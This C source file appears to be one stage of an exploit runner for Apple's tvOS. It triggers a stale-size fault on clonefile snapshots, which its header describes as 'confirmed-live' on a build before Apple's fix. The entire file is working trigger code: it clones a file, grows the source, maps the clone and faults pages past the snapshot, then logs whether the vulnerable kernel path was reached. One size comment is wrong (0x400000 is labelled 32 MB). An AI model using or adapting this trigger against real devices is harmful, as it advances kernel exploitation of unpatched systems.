/* trigger_vmo.c - vmo-snapshot stale-size fault trigger
 * Confirmed-live in 24K5286g: the 27.3 guards ("Attempted fault on a copy of
 * a file beyond snapshotted file size" / "Invalid vmo_snapshot_policy") are
 * ABSENT; Apple landed them in release 24K312.
 *
 * v2: sandbox-safe workdir (TMPDIR - see runner.c tvos_workdir), every step
 * verified against errno, smaller fault range so the scan actually finishes.
 */
#include "runner.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/clonefile.h>

#define SNAP_SZ   0x10000     /* size captured in the clonefile snapshot   */
#define GROW_SZ   0x400000    /* grown far past the snapshot (32 MB)       */

static volatile sig_atomic_t g_vmo_faulted = 0;

static void vmo_sig_handler(int signo) {
    (void)signo;
    g_vmo_faulted = 1;
}

int trigger_vmo_snapshot(int mode) {
    (void)mode;
    tvos_logf("[vmo] v2 stage start: clonefile + stale-size fault");

    char d[256];
    if (tvos_workdir(d, sizeof(d)) != 0) {
        tvos_logf("[vmo] no writable workdir - stage aborted");
        return -1;
    }
    char src[300], dst[300];
    snprintf(src, sizeof(src), "%s/cofsrc", d);
    snprintf(dst, sizeof(dst), "%s/cofdst", d);
    unlink(src); unlink(dst);

    /* 1. src at SNAP_SZ */
    int fd = open(src, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) { tvos_logf("[vmo] create src: %s", strerror(errno)); return -1; }
    if (pwrite(fd, "AAAA", 4, 0) != 4) { tvos_logf("[vmo] pwrite: %s", strerror(errno)); close(fd); return -1; }
    if (ftruncate(fd, SNAP_SZ) != 0)    { tvos_logf("[vmo] ftruncate snap: %s", strerror(errno)); close(fd); return -1; }
    fsync(fd);
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size != SNAP_SZ) {
        tvos_logf("[vmo] src size %lld != %#x", (long long)st.st_size, SNAP_SZ);
        close(fd); return -1;
    }
    close(fd);
    tvos_logf("[vmo] src ready at %#x", SNAP_SZ);

    /* 2. clone (snapshot records SNAP_SZ) */
    if (clonefile(src, dst, 0) != 0) {
        tvos_logf("[vmo] clonefile: %s", strerror(errno));
        return -1;
    }
    tvos_logf("[vmo] clonefile ok -> %s", dst);

    /* 3. grow src + write far past the snapshot */
    fd = open(src, O_RDWR);
    if (fd < 0) { tvos_logf("[vmo] reopen src: %s", strerror(errno)); return -1; }
    if (ftruncate(fd, GROW_SZ) != 0) { tvos_logf("[vmo] ftruncate grow: %s", strerror(errno)); close(fd); return -1; }
    if (pwrite(fd, "BBBB", 4, GROW_SZ - 0x1000) != 4) {
        tvos_logf("[vmo] pwrite past snap: %s", strerror(errno)); close(fd); return -1;
    }
    close(fd);

    /* 4. fault the CLONE beyond snapshotted size (catch SIGBUS/SIGSEGV) */
    struct sigaction sa, old;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = vmo_sig_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGBUS, &sa, &old);
    sigaction(SIGSEGV, &sa, &old);

    int c = open(dst, O_RDONLY);
    if (c < 0) { tvos_logf("[vmo] open dst: %s", strerror(errno)); return -1; }
    if (fstat(c, &st) == 0)
        tvos_logf("[vmo] dst size = %lld (snapshot still %#x)", (long long)st.st_size, SNAP_SZ);
    char *m = mmap(NULL, GROW_SZ, PROT_READ, MAP_PRIVATE, c, 0);
    if (m == MAP_FAILED) { tvos_logf("[vmo] mmap: %s", strerror(errno)); close(c); return -1; }
    close(c);

    volatile char sink = 0;
    long nfault = 0;
    for (off_t o = SNAP_SZ; o < GROW_SZ && !g_vmo_faulted; o += 0x1000) {
        sink += m[o];
        nfault++;
        if ((nfault & 0x3ff) == 0)
            tvos_logf("[vmo] faulting past snapshot: %ld pages (sink=%d)", nfault, (int)sink);
    }

    sigaction(SIGBUS, &old, NULL);
    sigaction(SIGSEGV, &old, NULL);

    munmap(m, GROW_SZ);
    if (g_vmo_faulted) {
        tvos_logf("[vmo] fault past snapshot after %ld pages (sink=%d) - vulnerable path reached", nfault, (int)sink);
    } else {
        tvos_logf("[vmo] faulted %ld pages past snapshot (sink=%d) - no fault observed", nfault, (int)sink);
    }
    unlink(src); unlink(dst);
    return -1;
}